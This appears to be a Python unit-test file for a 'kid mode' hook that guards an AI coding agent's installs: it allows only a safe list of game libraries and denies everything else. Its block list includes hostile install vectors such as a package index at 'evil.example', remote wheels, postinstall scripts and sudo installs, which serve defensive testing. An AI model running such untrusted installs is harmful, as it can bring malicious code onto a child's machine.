"""install-guard: safe-list installs go ahead, everything else is blocked (no prompts)."""

import json
import unittest

from hook_harness import HookTestCase


class InstallGuardTest(HookTestCase):
    script = "install_guard.py"

    SAFE = [
        "pip install pygame", "pip3 install pygame-ce", "python -m pip install pygame",
        "python3 -m pip install --user arcade", "py -m pip install pgzero",
        "pip install Pygame==2.6.1", "pip install -U pillow matplotlib", "pip install pygame_ce",
        "npm install phaser", "npm i p5 three", "npm install --save-dev matter-js",
        "npm install phaser@3.80.1", "yarn add kaplay", "pnpm add howler",
        "cd game && npm install phaser",
    ]

    BLOCKED = [
        "pip install free-robux-gen", "pip install pygame requests",
        "pip install git+https://github.com/someone/thing", "pip install ./downloaded_thing",
        "pip install https://example.com/x.whl", "pip install -r requirements.txt",
        "pip install -e .", "pip install --index-url https://evil.example/simple pygame",
        "pip install --target C:/Windows pygame", "pip uninstall pygame",
        "pip download pygame", "sudo pip install pygame", "pip install --break-system-packages pygame",
        "npm install -g phaser", "npm install left-pad", "npm install @someone/phaser",
        "npm install github:someone/phaser", "npx create-react-app x", "npm exec cowsay",
        "pnpm dlx cowsay", "bunx cowsay", "uvx cowsay", "pipx install black",
        "brew install python-tk", "sudo apt install python3-tk", "winget install Python.Python.3.12",
        "choco install python", "scoop install git", "conda install numpy", "gem install colorize",
        "cargo install ripgrep", "go install example.com/x@latest", "uv pip install pygame",
        "code --install-extension ms-python.python", "Install-Module PSReadLine",
        "python -m ensurepip", "bash -c 'pip install requests'",
        "pip install pygame && pip install requests",
        "cargo add rand", "go get github.com/someone/thing", "dotnet add package Newtonsoft.Json",
        "dotnet tool install -g x", "nuget install x", "luarocks install penlight", "bundle install",
        "gem install colorize", "vcpkg install fmt", "swift package update",
    ]

    def test_safe_installs_are_allowed_without_a_prompt(self):
        for cmd in self.SAFE:
            with self.subTest(cmd=cmd):
                out = self.shell(cmd)
                self.assertIsNotNone(out, cmd)
                self.assertEqual(self.decision(out), "allow", cmd)

    def test_unsafe_installs_are_blocked(self):
        for cmd in self.BLOCKED:
            with self.subTest(cmd=cmd):
                out = self.shell(cmd)
                self.assertDecision("deny", out, cmd)
                self.assertIn("Nothing was installed", out["hookSpecificOutput"]["permissionDecisionReason"])

    def test_powershell_tool_too(self):
        self.assertDecision("allow", self.shell("python -m pip install pygame", tool_name="PowerShell"))
        self.assertDecision("deny", self.shell("winget install Python.Python.3.12", tool_name="PowerShell"))

    def test_parent_can_extend_the_list(self):
        (self.project / ".kid-mode").write_text("Kid mode is on.\nallow: pymunk, tone\n")
        self.assertDecision("allow", self.shell("pip install pymunk"))
        self.assertDecision("allow", self.shell("npm install tone"))
        self.assertDecision("deny", self.shell("pip install requests"))

    def test_bare_npm_install_checks_package_json(self):
        pj = self.project / "package.json"
        pj.write_text(json.dumps({"dependencies": {"phaser": "^3.80.0"}}))
        self.assertDecision("allow", self.shell("npm install"))
        pj.write_text(json.dumps({"dependencies": {"phaser": "^3.80.0", "evil-pkg": "1.0.0"}}))
        self.assertDecision("deny", self.shell("npm install"))
        pj.write_text(json.dumps({"dependencies": {"phaser": "1"}, "scripts": {"postinstall": "node x.js"}}))
        self.assertDecision("deny", self.shell("npm install"))
        pj.unlink()
        self.assertDecision("deny", self.shell("npm install"))

    def test_mixed_commands_are_not_auto_allowed(self):
        # A safe install chained with something else falls back to the normal flow.
        self.assertEqual(self.decision(self.shell("pip install pygame")), "allow")
        self.assertIsNone(self.shell("pip install pygame && python game.py"))

    def test_normal_commands_pass_through(self):
        for cmd in ("python game.py", "pip --version", "pip list", "pip show pygame",
                    "npm run start", "npm test", "npm --version", "yarn --version",
                    "python -m venv .venv", "ls", "git status", "brew list",
                    "echo pip install is a phrase", "node main.js", "java Main.java",
                    "javac Main.java", "dotnet run", "dotnet build", "go run main.go",
                    "go build", "cargo run", "rustc main.rs -o main", "g++ main.cpp -o main",
                    "ruby main.rb", "lua main.lua"):
            with self.subTest(cmd=cmd):
                self.assertDecision("allow", self.shell(cmd), cmd)

    def test_ignores_non_shell_tools(self):
        self.assertDecision("allow", self.tool("Write", file_path=str(self.project / "x.py"), content="pip install x"))

    def test_does_nothing_when_kid_mode_off(self):
        self.kid_mode_off()
        self.assertIsNone(self.shell("pip install free-robux-gen"))
        self.assertIsNone(self.shell("pip install pygame"))

    def assertDecision(self, expected, output, label=""):
        actual = self.decision(output)
        if expected == "allow" and output is None:
            return  # passing through untouched also lets the command run
        self.assertEqual(actual, expected, f"{label}: {output}")


if __name__ == "__main__":
    unittest.main()
